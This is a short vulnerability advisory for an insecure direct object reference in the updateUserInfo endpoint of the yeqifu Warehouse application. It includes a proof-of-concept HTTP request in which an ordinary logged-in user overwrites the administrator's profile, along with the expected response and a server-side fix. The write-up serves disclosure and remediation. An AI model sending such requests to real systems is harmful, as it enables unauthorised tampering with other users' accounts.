# Warehouse — IDOR in updateUserInfo (WH-VULN-008)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | IDOR |
| CWE | CWE-639 |
| Auth | Any logged-in user |

## Summary

`updateUserInfo` updates by client-supplied `id`. No check that `id` equals the session user.

## Code

`UserController.updateUserInfo` → `updateById(userVo)` without binding to session id.

## PoC

As `lisi` (id=4), edit admin (id=1):

```http
POST /user/updateUserInfo HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=SESSION_LISI
Connection: close

id=1&name=IDOR_POC_TEST&remark=poc
```

Expected: `{"code":200,"msg":"修改成功"}`

## Impact

Change other users’ profile / avatar fields.

## Fix

Force `id` from session server-side; reject mismatches.

## References

- `POC_VERIFICATION_REPORT.md` §8

## Evidence (auto-captured)

![WH-VULN-008-updateUserInfo.png](./screenshots/WH-VULN-008-updateUserInfo.png)

![WH-VULN-008-loadUserById.png](./screenshots/WH-VULN-008-loadUserById.png)
